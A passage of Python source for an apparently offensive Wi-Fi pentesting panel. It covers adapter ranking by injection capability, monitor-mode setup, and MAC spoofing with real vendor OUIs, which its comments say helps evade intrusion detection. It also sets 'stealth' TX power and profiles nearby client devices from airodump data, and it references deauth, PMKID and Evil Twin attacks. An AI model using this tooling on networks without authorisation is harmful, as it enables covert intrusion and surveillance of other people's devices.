            rows.append((phy, name, s.split()[1]))
    return rows


def monitor_iface_on_phy(phy):
    """Return the name of a monitor-type interface on `phy`, or None."""
    for p, name, typ in interface_table():
        if p == phy and typ == "monitor":
            return name
    return None


def managed_iface_on_phy(phy, fallback=None):
    """A NON-monitor interface on `phy` — what hostapd needs to host an AP (it
    wants a managed iface, not a wlanNmon monitor vif). Falls back to `fallback`
    when the phy only has a monitor vif (hostapd will then flip that type itself)."""
    for p, name, typ in interface_table():
        if p == phy and typ and typ.lower() != "monitor":
            return name
    return fallback


# ─── optional tooling & hardware capabilities ────────────────────────────────
OPTIONAL = ["hcxdumptool", "hcxpcapngtool", "hashcat", "aircrack-ng", "john",
            "wash", "reaver", "bully", "pixiewps", "mdk4", "aireplay-ng",
            "hostapd", "dnsmasq", "hostapd-wpe", "nmcli"]


def detect_tools():
    return {t: shutil.which(t) is not None for t in OPTIONAL}


def phy_has_5ghz(phy):
    if not phy:
        return False
    # 5 GHz data channels are 5150-5895 MHz. Match numerically so a 6 GHz-only
    # frequency (5955+) isn't mistaken for 5 GHz.
    for m in re.finditer(r"\*\s*(\d+)(?:\.\d+)?\s*MHz\b",
                         capture(["iw", "phy", phy, "info"])):
        if 5150 <= int(m.group(1)) <= 5895:
            return True
    return False


def phy_has_6ghz(phy):
    """True if the radio exposes any 6 GHz channel (5925-7125 MHz) — i.e. a
    Wi-Fi 6E card like the MediaTek MT7921AU / Alfa AWUS036AXML. Real detection
    from `iw phy`; never assumed."""
    if not phy:
        return False
    for m in re.finditer(r"\*\s*(\d+)(?:\.\d+)?\s*MHz\b",
                         capture(["iw", "phy", phy, "info"])):
        if 5925 <= int(m.group(1)) <= 7125:
            return True
    return False


def supported_frequencies(phy, want=("24", "5", "6"), tx_only=False):
    """Frequencies (MHz ints) the radio really exposes, filtered by band group:
    '24'=2400-2500, '5'=5150-5895, '6'=5925-7125. For passive scanning pass
    tx_only=False (6 GHz channels are often 'no IR' until an AP is heard, but
    can still be listened on). This drives `airodump-ng -C <freqs>` when a band
    letter can't express 6 GHz. Only ever returns channels the card lists."""
    if not phy:
        return []
    ranges = {"24": (2400, 2500), "5": (5150, 5895), "6": (5925, 7125)}
    sel = [ranges[w] for w in want if w in ranges]
    out = []
    for line in capture(["iw", "phy", phy, "info"]).splitlines():
        m = re.search(r"\*\s*(\d+)(?:\.\d+)?\s*MHz\b", line)
        if not m:
            continue
        low = line.lower()
        if "disabled" in low:                 # regulatory-off: can't even tune
            continue
        if tx_only and ("no ir" in low or "radar" in low):
            continue
        f = int(m.group(1))
        if any(lo <= f <= hi for lo, hi in sel):
            out.append(f)
    return list(dict.fromkeys(out))


def _airodump_band_args(iface, band):
    """airodump-ng hop arguments for a band token. 2.4/5 GHz use the proven
    --band path unchanged; any token including 6 GHz uses `-C <freqs>` because
    airodump-ng 1.7 has no 6 GHz band letter — hopping ONLY frequencies the
    radio reports. Falls back honestly to 2.4+5 if the card lists no 6 GHz."""
    if band in ("bg", "a", "abg"):
        return ["--band", band]
    want = {"6": ("6",), "all": ("24", "5", "6")}.get(band)
    if not want:
        return ["--band", "bg"]
    freqs = supported_frequencies(iface_phy(iface), want=want, tx_only=False)
    if not freqs:
        return ["--band", "abg"]
    return ["-C", ",".join(str(f) for f in freqs)]


def _tag_band(aps, token, iface=None, has6=None):
    """Tag APs found in a 6 GHz-only scan with band='6ghz'. airodump-ng 1.7's
    CSV has no frequency column and 6 GHz reuses channel numbers 1-233, so a
    bare channel can't tell 6 GHz from 2.4/5 GHz. A '6'-only scan hears nothing
    but 6 GHz, so every AP it returns is unambiguously 6 GHz — we record that so
    per-AP targeting never mis-tunes to the wrong band (honest, no-fake).

    CRITICAL (no-fake): only tag when the scan TRULY ran on 6 GHz. A card with
    no 6 GHz radio makes _airodump_band_args fall back to a 2.4+5 GHz ('abg')
    sweep even for the '6' token, so the APs it hears are 2.4/5 GHz — tagging
    them 6 GHz would be a lie AND would wrongly block every per-AP attack (deauth
    / capture / PMKID / Evil Twin) against real 2.4/5 GHz targets. When an iface
    is given we verify the radio actually exposes 6 GHz frequencies — the exact
    same test the arg builder uses to decide '-C <6 GHz freqs>' vs the abg
    fallback — before applying the tag, so the two can never disagree.

    `has6` lets a caller pass the 6 GHz-radio verdict in, computed ONCE, instead
    of re-running `iw phy info` on every scan frame (the live scan calls this each
    second). When has6 is None we fall back to the live check — identical result,
    same regulatory-aware source — so existing callers are unchanged."""
    if token != "6":
        return aps
    if has6 is None and iface is not None:
        has6 = bool(supported_frequencies(iface_phy(iface), want=("6",),
                                          tx_only=False))
    if iface is not None and not has6:
        return aps          # no real 6 GHz radio → the scan fell back to 2.4/5 GHz
    return [{**a, "band": "6ghz"} for a in aps]


def six_ghz_blocked(ap, action, iface=None):
    """Honest capability gate for a per-AP active op (capture/deauth/PMKID) on a
    6 GHz target. Returns True if the caller should STOP.

    6 GHz is ALLOWED when the adapter really exposes 6 GHz (phy_has_6ghz, read
    from `iw phy` — never assumed) and the exact centre frequency is known: the
    op then tunes by FREQUENCY (`iw set freq`, hcxdumptool `<N>c`, airodump
    `-C <MHz>`), not by the ambiguous bare channel number. It is REFUSED only
    when the card has no 6 GHz radio or the frequency can't be resolved — refused
    honestly, never silently retargeting the wrong band. Note surfaced to the
    operator: 6 GHz TX is often regulatory-gated ('no-IR' until an AP is heard),
    so a frame may not land — and that outcome is always reported truthfully."""
    if (ap or {}).get("band") != "6ghz":
        return False
    if iface and card_can_6ghz(iface) and channel_freq(ap):
        info(f"{NEON_YELLOW}6 GHz target{RESET} — {action} tunes by frequency "
             f"({channel_freq(ap)} MHz). {GHOST}6 GHz TX can be regulatory-gated "
             f"(no-IR); if frames don't land it's the regdomain — results are "
             f"reported honestly either way.{RESET}")
        return False
    if iface and not card_can_6ghz(iface):
        warn(f"{RED}6 GHz target{RESET} — this adapter has no 6 GHz radio, so "
             f"{action} can't reach it. Use a Wi-Fi 6E card (MT7921AU / Alfa "
             f"AWUS036AXML).")
    else:
        warn(f"{RED}6 GHz target{RESET} — can't resolve its exact frequency, so "
             f"{action} is refused rather than hit the wrong band. (6 GHz recon "
             f"— scan / harvest — still works.)")
    return True


def supported_channels(phy, tx_only=True):
    """Every channel the radio exposes (2.4 + 5 GHz), newest `iw` layout.

    Parses `iw phy <phy> info` lines like `* 2412 MHz [1] (20.0 dBm)`.
    With tx_only, channels marked `disabled`, `no IR` (passive/DFS — can't
    transmit) are skipped, since injection needs to actively send frames.
    """
    if not phy:
        return []
    chans = []
    for line in capture(["iw", "phy", phy, "info"]).splitlines():
        m = re.search(r"\*\s*\d+(?:\.\d+)?\s*MHz\s*\[(\d+)\]", line)
        if not m:
            continue
        low = line.lower()
        if tx_only and ("disabled" in low or "no ir" in low or "radar" in low):
            continue
        chans.append(m.group(1))
    # de-duplicate, preserve order (2.4 GHz first, then 5 GHz)
    return list(dict.fromkeys(chans))


# Driver families, by injection behavior — used to steer adapter choice in the
# field (e.g. pick the RTL8812AU antenna USB over the internal rtw88/brcmfmac).
_INJECT_GOOD = ("8812au", "8814au", "8821au", "8811au", "88xxau", "8188eu",
                "8187", "ath9k_htc", "carl9170", "mt76", "mt7601", "mt7612",
                "rt2800", "rt73", "zd1211", "8192cu", "8192eu", "rtl88xxau")
_INJECT_LIMITED = ("rtw88", "rtw89", "brcmfmac", "iwlwifi", "8821ce", "8822ce",
                   "8723", "wl")
# Chipsets where monitor mode is solid but ACTIVE injection is kernel/firmware-
# dependent and historically flaky (MediaTek MT7921/22/25 — e.g. the Alfa
# AWUS036AXML Wi-Fi 6E). We neither promise nor condemn injection here: the live
# injection_test is the real answer. Kept honest per the no-fake rule — a middle
# tier, not a false "✓".
_INJECT_CHIPDEP = ("mt7921", "mt7922", "mt7925")


def _adapter_hint(driver):
    """Quick injection-capability read for an adapter, by its driver name."""
    d = (driver or "").lower()
    if any(k in d for k in _INJECT_CHIPDEP):
        return f"{YELLOW}△ monitor ✓, injection kernel-dependent — test it{RESET}"
    if any(k in d for k in _INJECT_GOOD):
        return f"{GREEN}✓ injection-capable{RESET}"
    if any(k in d for k in _INJECT_LIMITED):
        return f"{YELLOW}△ limited/no injection{RESET}"
    return f"{GHOST}? unknown — run Card Check{RESET}"


def _score_interface(iface):
    """Rank an adapter for Wi-Fi pentesting WITHOUT transmitting — pure iw/sysfs
    reads. Uses the panel's own injection buckets (so it's consistent with every
    other capability read), then credits bands + AP mode. Works for ANY chipset/
    driver (name-agnostic); unknown chips get a neutral score, never zero.
    Returns (score, injection_label, driver)."""
    drv = card_driver(iface) or ""
    dl = drv.lower()
    phy = iface_phy(iface)
    if any(k in dl for k in _INJECT_GOOD):
        s, inj = 100, "injection-capable"
    elif any(k in dl for k in _INJECT_CHIPDEP):
        s, inj = 60, "injection kernel-dependent"
    elif any(k in dl for k in _INJECT_LIMITED):
        # A USB rtw88 chip with a real DKMS injection path beats a dead-end one.
        if any(k in dl for k in ("8822bu", "8812bu", "8821cu")):
            s, inj = 45, "limited now · DKMS can rescue"
        else:
            s, inj = 25, "injection unreliable"
    else:
        s, inj = 35, "injection unknown (test it)"
    if phy and phy_has_6ghz(phy):
        s += 15
    if phy and phy_has_5ghz(phy):
        s += 10
    if _supports_ap(iface):
        s += 4
    return s, inj, drv


def rank_interfaces(ifaces):
    """Every wireless interface scored + sorted best-first for pentesting.
    Returns a list of (score, injection_label, driver, iface)."""
    scored = [(*_score_interface(i), i) for i in ifaces]
    scored.sort(key=lambda x: x[0], reverse=True)
    return scored


def select_interface():
    """Auto-detect every adapter, rank them best-first, and default to the best —
    whatever the chipset. The user can always override; nothing is assumed."""
    ifaces = wireless_interfaces()
    if not ifaces:
        die("no wireless interfaces found")
    ranked = rank_interfaces(ifaces)
    if len(ifaces) == 1:
        _s, inj, drv, name = ranked[0]
        ok(f"using the only wireless interface: {BOLD}{name}{RESET} "
           f"{GHOST}({drv or 'driver ?'} · {inj}){RESET}")
        return name
    print()
    info("adapters auto-detected — ranked BEST-FIRST for Wi-Fi pentesting:")
    for i, (_s, inj, drv, name) in enumerate(ranked, 1):
        best = (f"  {NEON_GREEN}{BOLD}◉ best — auto-selected{RESET}"
                if i == 1 else "")
        print(f"    {BOLD}{i}{RESET}. {BOLD}{name}{RESET}  "
              f"{GHOST}{drv or 'driver ?'}{RESET}  {_adapter_hint(drv)}{best}")
    print(f"  {GHOST}ranked by injection capability, then bands (6/5 GHz) + AP "
          f"mode.{RESET}")
    pick = ask_int("use which? (Enter = best)", 1, len(ranked), default=1)
    chosen = ranked[pick - 1][3]
    ok(f"using {BOLD}{chosen}{RESET}")
    return chosen


def do_switch_adapter(state):
    """Hot-swap to another adapter mid-session — no restart. Brings the new radio
    up in monitor mode FIRST; only on success does it tear down the old one, so a
    failed switch leaves you on the working adapter. Re-tests injection and
    re-probes capabilities, so the menu/loudness/gating all follow the new card."""
    if state.get("offline"):
        warn("offline mode — no radios to switch.")
        ask("press Enter to return to the panel", default="")
        return
    cur = state.get("_mon")
    cur_phy = (cur.phy if cur else None) or iface_phy(state.get("iface"))
    # Candidates = one managed iface per phy that ISN'T the current radio's phy.
    byphy = {}
    for i in wireless_interfaces():
        p = iface_phy(i)
        if p and p != cur_phy and p not in byphy:
            byphy[p] = i
    cands = list(byphy.values())
    _clear_screen()
    _top("// SWITCH ADAPTER", f"{GHOST}hot-swap radios · no restart{RESET}")
    curdrv = card_driver(state.get("iface")) if state.get("iface") else "?"
    _row(f" {GHOST}current{RESET}  {NEON_CYAN}{BOLD}{state.get('iface')}{RESET} "
         f"{GHOST}· {curdrv}{RESET}")
    _bot()
    if not cands:
        print()
        info("only one radio detected — nothing to switch to.")
        info("plug in another adapter and run this again.")
        ask("press Enter to return to the panel", default="")
        return
    ranked = rank_interfaces(cands)
    print(f"\n  {NEON_CYAN}{BOLD}other adapters (best-first):{RESET}")
    for i, (_s, inj, drv, name) in enumerate(ranked, 1):
        best = f"  {NEON_GREEN}◉ best{RESET}" if i == 1 else ""
        print(f"    {BOLD}{i}{RESET}. {BOLD}{name}{RESET}  "
              f"{GHOST}{drv or 'driver ?'}{RESET}  {_adapter_hint(drv)}{best}")
    pick = ask_int("switch to which? (Enter = best · 0 = cancel)", 0,
                   len(ranked), default=1)
    if pick == 0:
        return
    new_iface = ranked[pick - 1][3]
    # Bring the NEW adapter up FIRST; keep the old one until this succeeds.
    info(f"bringing up {BOLD}{new_iface}{RESET} in monitor mode ...")
    try:
        newmon = MonitorMode(new_iface,
                             random_mac=bool(state.get("random_mac")),
                             mac_vendor=bool(state.get("mac_vendor", True)),
                             tx_stealth=bool(state.get("tx_stealth", False)))
        newmon.__enter__()
    except Exception as exc:                       # noqa: BLE001
        err(f"could not switch: {exc}")
        warn("staying on the current adapter — nothing changed.")
        ask("press Enter to return to the panel", default="")
        return
    # Success → tear down the old adapter, then adopt the new one.
    if cur:
        cur.__exit__(None, None, None)
    state["_mon"] = newmon
    state["iface"] = newmon.iface
    state["injection"] = injection_test(newmon.iface, retries=0,
                                        channels=["1", "6", "11"])
    probe_capabilities(state)
    inj_mark = "✓ working" if state["injection"] else "✗ / run Card Check"
    ok(f"switched to {BOLD}{newmon.iface}{RESET} "
       f"{GHOST}({card_driver(newmon.iface)}){RESET} — injection {inj_mark}")
    info("the menu, loudness and gating now follow the new card.")
    ask("press Enter to return to the panel", default="")


# ─── monitor mode (with guaranteed restore) ──────────────────────────────────
# Real, globally-assigned vendor OUIs (first 3 bytes) of ubiquitous consumer
# Wi-Fi gear. Spoofing to one of these makes the card look like one more phone /
# laptop in the room — a WIDS can't flag it the way it flags a locally-
# administered 02:.. address (which screams "randomized / spoofed"). These are
# public IEEE assignments; the low 3 bytes are still randomized per session.
VENDOR_OUIS = [
    ("Apple",        (0x3C, 0x15, 0xC2)),
    ("Apple",        (0xF0, 0x18, 0x98)),
    ("Apple",        (0xA4, 0x83, 0xE7)),
    ("Samsung",      (0x5C, 0x0A, 0x5B)),
    ("Samsung",      (0x1C, 0x62, 0xB8)),
    ("Intel",        (0x34, 0x02, 0x86)),
    ("Intel",        (0x7C, 0xB2, 0x5C)),
    ("Google",       (0x3C, 0x5A, 0xB4)),
    ("Xiaomi",       (0x64, 0xCC, 0x2E)),
    ("Huawei",       (0x00, 0xE0, 0xFC)),
    ("Dell",         (0xF8, 0xBC, 0x12)),
    ("Sony",         (0xD8, 0xD4, 0x3C)),
    ("LG",           (0x00, 0x1C, 0x62)),
    ("Cisco",        (0x00, 0x1A, 0xA1)),
    ("TP-Link",      (0x50, 0xC7, 0xBF)),
]


def _rand_mac(vendor=True):
    """A random unicast MAC. With vendor=True (OPSEC default) it uses a REAL
    vendor OUI so it blends in; with vendor=False it falls back to a locally-
    administered 02:.. address (honest, but obviously randomized)."""
    if vendor:
        _name, oui = random.choice(VENDOR_OUIS)
        tail = [random.randint(0, 255) for _ in range(3)]
        return ":".join("%02x" % b for b in (*oui, *tail))
    first = (random.randint(0, 255) & 0xFC) | 0x02   # unicast, locally-admin
    return ":".join(["%02x" % first] +
                    ["%02x" % random.randint(0, 255) for _ in range(5)])


def _mac_vendor(mac):
    """Name of the vendor whose OUI `mac` starts with, or None. Used only to
    describe an honestly-spoofed MAC in the OPSEC row — never to fake anything."""
    try:
        head = tuple(int(x, 16) for x in mac.split(":")[:3])
    except (ValueError, AttributeError):
        return None
    for name, oui in VENDOR_OUIS:
        if head == oui:
            return name
    return None


def _mac_hidden(state, mac=None):
    """True if the card's MAC is NOT its real hardware MAC right now — i.e. we
    spoofed it (vendor OUI or locally-administered 02:..). Trusts the monitor's
    VERIFIED spoof flag first (a vendor OUI has no 02: bit, so the LAA proxy alone
    would wrongly read it as exposed), then falls back to the LAA bit. One honest
    source of truth for every 'is my MAC hidden?' check in the panel."""
    if bool(getattr(state.get("_mon"), "spoofed", False)):
        return True
    if mac is None and state.get("iface"):
        mac = get_mac(state["iface"])
    return _is_laa(mac) if mac else False


def get_mac(iface):
    """Current MAC of an interface, or None."""
    if not iface:
        return None
    try:
        with open(f"/sys/class/net/{iface}/address", encoding="utf-8") as fh:
            return fh.read().strip() or None
    except OSError:
        m = re.search(r"ether\s+([0-9a-f:]{17})",
                      capture(["ip", "link", "show", iface]))
        return m.group(1) if m else None


def set_mac(iface, mac):
    """Set an interface's MAC (iface is bounced down/up). Returns True if it took."""
    run(["ip", "link", "set", iface, "down"])
    changed = run(["ip", "link", "set", iface, "address", mac]).returncode == 0
    run(["ip", "link", "set", iface, "up"])
    return changed and get_mac(iface) == mac


def _is_laa(mac):
    """True if `mac` is a locally-administered (randomized) address."""
    try:
        return bool(int(mac.split(":")[0], 16) & 0x02)
    except (ValueError, AttributeError, IndexError):
        return False


# The live monitor session (set in MonitorMode.__enter__). Lets the RF-changing
# chokepoints below flag that the global reg domain / TX power were altered, so
# __exit__ knows to put them back. None when no monitor is active (e.g. headless
# tests / offline mode), where _mark_rf_touched is a harmless no-op.
_ACTIVE_MON = None


def _mark_rf_touched():
    """Record that we changed a global/radio RF setting (reg domain or TX power),
    so the active monitor restores it on exit. Safe no-op with no live monitor."""
    if _ACTIVE_MON is not None:
        _ACTIVE_MON.touched_rf = True


class MonitorMode:
    """Context manager: enable monitor mode, restore managed mode on exit.

    Tries several strategies (drivers vary wildly — rtw88 rejects the usual
    ones) and verifies each actually produced a monitor interface before
    accepting it. Exposes `.iface` as the monitor interface name to use.
    With random_mac, the monitor interface gets a randomized MAC (real OPSEC —
    verified, and restored on exit).
    """

    def __init__(self, iface, random_mac=False, mac_vendor=True,
                 tx_stealth=False):
        self.orig = iface          # the managed interface we started from
        self.phy = iface_phy(iface)
        self.iface = iface          # updated to the monitor iface in __enter__
        self.created_vif = None     # a vif we added and must delete
        self.changed_inplace = None  # an iface whose type we flipped
        self.random_mac = random_mac
        self.mac_vendor = mac_vendor   # True = real vendor OUI, False = 02:.. LAA
        self.tx_stealth = tx_stealth   # True = clamp TX to a low, quiet level
        self.orig_mac = None        # real MAC to restore on exit
        self.spoofed = False        # did a spoof actually TAKE? (honest flag)
        self.spoof_desc = ""        # human description of the spoof, if any
        self.orig_reg = None        # system regulatory domain at startup (global!)
        self.touched_rf = False     # did we ever change reg-domain / TX power?

    def _spoof_mac(self):
        """Randomize the monitor interface's MAC, verifying it actually took.
        Honest: self.spoofed is set True ONLY if the card accepted the new MAC;
        if the driver refuses, the real MAC stays on air and the panel says so."""
        real = get_mac(self.iface)
        newmac = _rand_mac(vendor=self.mac_vendor)
        if set_mac(self.iface, newmac):
            self.orig_mac = real
            self.spoofed = True
            vend = _mac_vendor(newmac)
            self.spoof_desc = (f"vendor OUI · {vend}" if vend
                               else "locally-administered")
            ok(f"MAC spoofed → {BOLD}{newmac}{RESET} "
               f"{GHOST}({self.spoof_desc}; was {real}){RESET}")
        else:
            self.orig_mac = None
            self.spoofed = False
            self.spoof_desc = ""
            warn("could not set a spoofed MAC (driver may not allow it) — "
                 "the card's REAL MAC is on air")

    def _apply_tx_stealth(self):
        """Clamp TX power to a low, quiet level (minimum viable reach). Honest:
        reports the card's actual resulting level, and only acts if asked."""
        if not self.tx_stealth:
            return
        self.touched_rf = True
        run(["iw", "dev", self.iface, "set", "txpower", "fixed", "500"])
        txt = capture(["iw", "dev", self.iface, "info"])
        m = re.search(r"txpower\s+([\d.]+)\s*dBm", txt)
        if m:
            ok(f"TX-stealth: power clamped to {BOLD}{m.group(1)} dBm{RESET} "
               f"{GHOST}(low & quiet — minimum viable reach){RESET}")
        else:
            warn("TX-stealth requested; card reported no power level (driver "
                 "may ignore it)")

    def respoof(self):
        """Live 'new identity': roll a fresh spoofed MAC on the running monitor
        interface. Returns the new MAC on success, else None."""
        if not self.iface:
            return None
        prev = get_mac(self.iface)
        newmac = _rand_mac(vendor=self.mac_vendor)
        if set_mac(self.iface, newmac):
            if self.orig_mac is None:
                self.orig_mac = prev      # remember the first real MAC to restore
            self.spoofed = True
            vend = _mac_vendor(newmac)
            self.spoof_desc = (f"vendor OUI · {vend}" if vend
                               else "locally-administered")
            return newmac
        return None

    def _verify(self):
        """Give the device a moment, then look for a monitor iface on our phy."""
        time.sleep(1)
        return monitor_iface_on_phy(self.phy)

    def _accept(self, monif, how):
        self.iface = monif
        ok(f"monitor mode active on {BOLD}{monif}{RESET} ({how})")
        if self.random_mac:
            self._spoof_mac()
        self._apply_tx_stealth()
        # AUTO: kill power-save the moment we're in monitor mode — the radio then
        # stays awake to hear faint/distant frames (pure RX-range win, zero TX).
        # Best-effort; _disable_power_save only reports when it actually took.
        _disable_power_save(monif)
        return self

    def __enter__(self):
        global _ACTIVE_MON
        _ACTIVE_MON = self
        info(f"enabling monitor mode on {BOLD}{self.orig}{RESET} "
             f"({self.phy}) ...")
        if not self.phy:
            raise RuntimeError(f"could not determine the phy for {self.orig}")
        # Remember the system-wide regulatory domain BEFORE anything touches it,
        # so a Max-range reg-domain change (iw reg set) is undone on exit — it is
        # global and would otherwise outlive the panel on EVERY wireless app until
        # reboot. Captured raw (incl. the world domain '00'), never a guess.
        if shutil.which("iw") and self.orig_reg is None:
            try:
                _m = re.search(r"country\s+([A-Z0-9]{2}):",
                               capture(["iw", "reg", "get"]))
                self.orig_reg = _m.group(1) if _m else None
            except Exception:  # noqa: BLE001
                self.orig_reg = None
        # Clear rfkill soft-blocks, or `ip link set ... up` fails with exit 2.
        if shutil.which("rfkill"):
            run(["rfkill", "unblock", "all"])
        # Kill processes that fight for the card (best effort).
        run(["airmon-ng", "check", "kill"])

        monname = f"{self.orig}mon"

        # Strategy 1: add a dedicated monitor vif alongside the managed one.
        run(["iw", "phy", self.phy, "interface", "add", monname,
             "type", "monitor"])
        run(["ip", "link", "set", monname, "up"])
        found = self._verify()
        if found:
            self.created_vif = found
            return self._accept(found, "added vif")
        run(["iw", "dev", monname, "del"])  # clean up a partial attempt

        # Strategy 2: flip the existing interface in place.
        if self.orig in wireless_interfaces():
            run(["ip", "link", "set", self.orig, "down"])
            run(["iw", "dev", self.orig, "set", "type", "monitor"])
            run(["ip", "link", "set", self.orig, "up"])
            found = self._verify()
            if found:
                self.changed_inplace = self.orig
                return self._accept(found, "in-place")

        # Strategy 3: delete the managed iface, then add a monitor vif.
        run(["iw", "dev", self.orig, "del"])
        run(["iw", "phy", self.phy, "interface", "add", monname,
             "type", "monitor"])
        run(["ip", "link", "set", monname, "up"])
        found = self._verify()
        if found:
            self.created_vif = found
            return self._accept(found, "del+add")

        # Strategy 4: let airmon-ng try its driver-specific handling.
        run(["airmon-ng", "start", self.orig], quiet=False)
        found = self._verify()
        if found:
            self.created_vif = found
            return self._accept(found, "airmon-ng")

        raise RuntimeError(
            f"could not enable monitor mode on {self.orig} ({self.phy}) by any "
            f"method — this driver may not support it. Try the other adapter "
            f"(e.g. wlan1) at the interface prompt.")

    def __exit__(self, *exc):
        # Idempotent: a mid-session adapter switch tears this one down early,
        # then main()'s finally calls __exit__ again — restore only once.
        if getattr(self, "_restored", False):
            return False
        self._restored = True
        info("restoring managed mode ...")
        # Put the real MAC back before we tear the interface down.
        if self.orig_mac and self.iface in wireless_interfaces():
            set_mac(self.iface, self.orig_mac)
        if self.created_vif:
            run(["ip", "link", "set", self.created_vif, "down"])
            run(["iw", "dev", self.created_vif, "del"])
        elif self.changed_inplace:
            run(["ip", "link", "set", self.changed_inplace, "down"])
            run(["iw", "dev", self.changed_inplace, "set", "type", "managed"])
            run(["ip", "link", "set", self.changed_inplace, "up"])
        # Undo global/radio RF changes (reg domain + fixed TX power) so the box is
        # left exactly as we found it. Reg domain is SYSTEM-WIDE — not restoring it
        # would silently re-regulate every other wireless app until reboot.
        if self.touched_rf and shutil.which("iw"):
            if self.orig_reg:
                run(["iw", "reg", "set", self.orig_reg])
            # Hand TX power back to automatic/regulatory control on the real iface,
            # and clear any Extreme-profile legacy bitrate lock (no args = auto).
            # Power-save is reasserted by the NetworkManager restart below.
            tgt = self.orig if self.orig in wireless_interfaces() else self.iface
            if tgt in wireless_interfaces():
                run(["iw", "dev", tgt, "set", "txpower", "auto"])
                run(["iw", "dev", tgt, "set", "bitrates"])
        # Restart networking — this also recreates any managed iface we deleted.
        if shutil.which("systemctl"):
            run(["systemctl", "restart", "NetworkManager"])
        ok("interface restored"
           + (f" {GHOST}(reg domain → {self.orig_reg or 'default'}, TX power "
              f"→ auto){RESET}" if self.touched_rf else ""))
        return False


# ─── airodump CSV parsing ────────────────────────────────────────────────────
def _airodump_essid(raw, cols):
    """ESSID from an airodump AP CSV row, comma-safe. The ESSID sits between the
    ID-length field (index 12) and the trailing Key field and may itself contain
    commas — so a naive cols[13] truncates it and shifts the columns. airodump
    writes the ESSID's exact byte length in ID-length, so we slice that many
    chars starting just after the 13th comma of the raw row (skipping airodump's
    one separator space). This also stops cleanly before the Key field. Falls
    back to joining the middle fields if ID-length is missing/garbage."""
    try:
        id_len = int(cols[12])
    except (ValueError, IndexError):
        id_len = -1
    idx = -1
    for _ in range(13):                 # walk to just past the 13th comma
        idx = raw.find(",", idx + 1)
        if idx == -1:
            break
    if idx != -1 and id_len >= 0:
        essid = raw[idx + 1:]
        if essid[:1] == " ":            # airodump pads fields with ", "
            essid = essid[1:]
        return essid[:id_len] or "<hidden>"
    body = (",".join(cols[13:-1]) if len(cols) > 14
            else (cols[13] if len(cols) > 13 else ""))
    return body.strip() or "<hidden>"


def parse_airodump_csv(path):
    """Return (aps, stations) from an airodump-ng CSV file."""
    aps, stations = [], []
    try:
        with open(path, encoding="utf-8", errors="replace") as fh:
            text = fh.read()
    except FileNotFoundError:
        return aps, stations

    section = None
    for line in text.splitlines():
        line = line.strip()
        if not line:
            continue
        if line.startswith("BSSID,"):
            section = "ap"
            continue
        if line.startswith("Station MAC,"):
            section = "sta"
            continue
        cols = [c.strip() for c in line.split(",")]
        if section == "ap" and len(cols) >= 14:
            aps.append({
                "bssid": cols[0],
                "channel": cols[3],
                "privacy": cols[5],
                "cipher": cols[6],          # CCMP / TKIP / GCMP / WEP …
                "auth": cols[7],            # PSK / SAE / MGT(802.1X) / OWE …
                "power": cols[8],
                "essid": _airodump_essid(line, cols),
            })
        elif section == "sta" and len(cols) >= 6:
            if cols[5] and cols[5] != "(not associated)":
                # first/last-seen timestamps + probed ESSIDs are REAL airodump
                # fields we used to throw away — they're exactly the "how active
                # is this device" signal (recency + traffic history), so keep them.
                probes = ",".join(c for c in cols[6:] if c).strip()
                stations.append({
                    "mac": cols[0], "bssid": cols[5],
                    "power": cols[3], "packets": cols[4],
                    "first_seen": cols[1], "last_seen": cols[2],
                    "probes": probes})
    return aps, stations


# ─── client activity: how busy / how recent each device is ───────────────────
# All of this is derived ONLY from real airodump fields (packet counts + the
# first/last-seen timestamps). No-fake rule: "how active" is never invented —
# the live rate is a true packet delta between snapshots, and recency is the
# card's own last-heard timestamp. When we have no data we say so (— / "?").

def _sta_packets(s):
    """Cumulative frame count airodump has logged for a station (0 if unknown)."""
    if not isinstance(s, dict):
        return 0
    try:
        return int(str(s.get("packets", "0")).strip() or "0")
    except (ValueError, TypeError):
        return 0


def _adump_epoch(ts):
    """airodump 'YYYY-MM-DD HH:MM:SS' (local time) → epoch seconds, or 0.0.
    Used only to compare recency; a blank/odd value sorts as oldest."""
    if not ts:
        return 0.0
    try:
        return datetime.strptime(ts.strip(), "%Y-%m-%d %H:%M:%S").timestamp()
    except (ValueError, TypeError):
        return 0.0


def _sta_age(s, now=None):
    """Seconds since this device was last heard (from last_seen), or None if the
    timestamp is missing/unparseable."""
    if not isinstance(s, dict):
        return None
    e = _adump_epoch(s.get("last_seen"))
    if not e:
        return None
    return max(0.0, (now if now is not None else time.time()) - e)


def _age_tag(age):
    """Colour-coded 'last heard' chip: green = live now, yellow = recent, dim =
    stale/gone. age is seconds (None → unknown)."""
    if age is None:
        return f"{GHOST}  —{RESET}"
    if age < 5:
        txt, col = "now", NEON_GREEN
    elif age < 60:
        txt, col = f"{int(age)}s", NEON_GREEN if age < 15 else NEON_YELLOW
    elif age < 3600:
        txt, col = f"{int(age // 60)}m", GHOST
    else:
        txt, col = f"{int(age // 3600)}h", GHOST
    return f"{col}{txt:>4}{RESET}"


# Activity tiers by live packets-per-second. Thresholds are deliberately low:
# an idle associated phone still beacons/ARPs a trickle, while active browsing /
# streaming / downloads push tens-to-hundreds of frames a second.
_ACT_TIERS = [
    (0.0,  "idle",   lambda: GHOST),       # essentially silent
    (1.0,  "light",  lambda: NEON_CYAN),   # a frame or two a second
    (8.0,  "active", lambda: NEON_GREEN),  # steady traffic
    (40.0, "busy",   lambda: NEON_YELLOW), # heavy use
    (150.0, "HOT",   lambda: RED),         # streaming / bulk transfer
]


def _activity_tier(pps):
    """(word, colour) for a packets-per-second rate."""
    if pps is None:
        return ("?", GHOST)
    word, col = "idle", GHOST
    for thresh, name, colf in _ACT_TIERS:
        if pps >= thresh:
            word, col = name, colf()
    return (word, col)


def _activity_meter(pps, width=10):
    """A live traffic meter: a bar that fills with packet rate (log-scaled so a
    quiet trickle and a flood both read clearly) + the tier word. pps None → '?'.
    This is the heart of 'how active is this device' — it moves in real time."""
    word, col = _activity_tier(pps)
    if pps is None:
        return f"{GHOST}{'▱' * width}{RESET} {GHOST}{'?':<6}{RESET}"
    # log scale: 0 pps → empty, ~1 → ~30%, ~40 → ~80%, 150+ → full.
    frac = 0.0 if pps <= 0 else min(1.0, math.log10(pps + 1) / math.log10(201))
    filled = int(round(width * frac))
    bar = f"{col}{'▰' * filled}{GRID}{'▱' * (width - filled)}{RESET}"
    rate = f"{pps:4.0f}/s" if pps >= 1 else f"{GHOST} <1/s{RESET}"
    return f"{bar} {col}{word:<6}{RESET} {col}{rate}{RESET}"


def _annotate_live_rates(stations, prev, now_mono):
    """Compute a live packets-per-second for each station from the delta since the
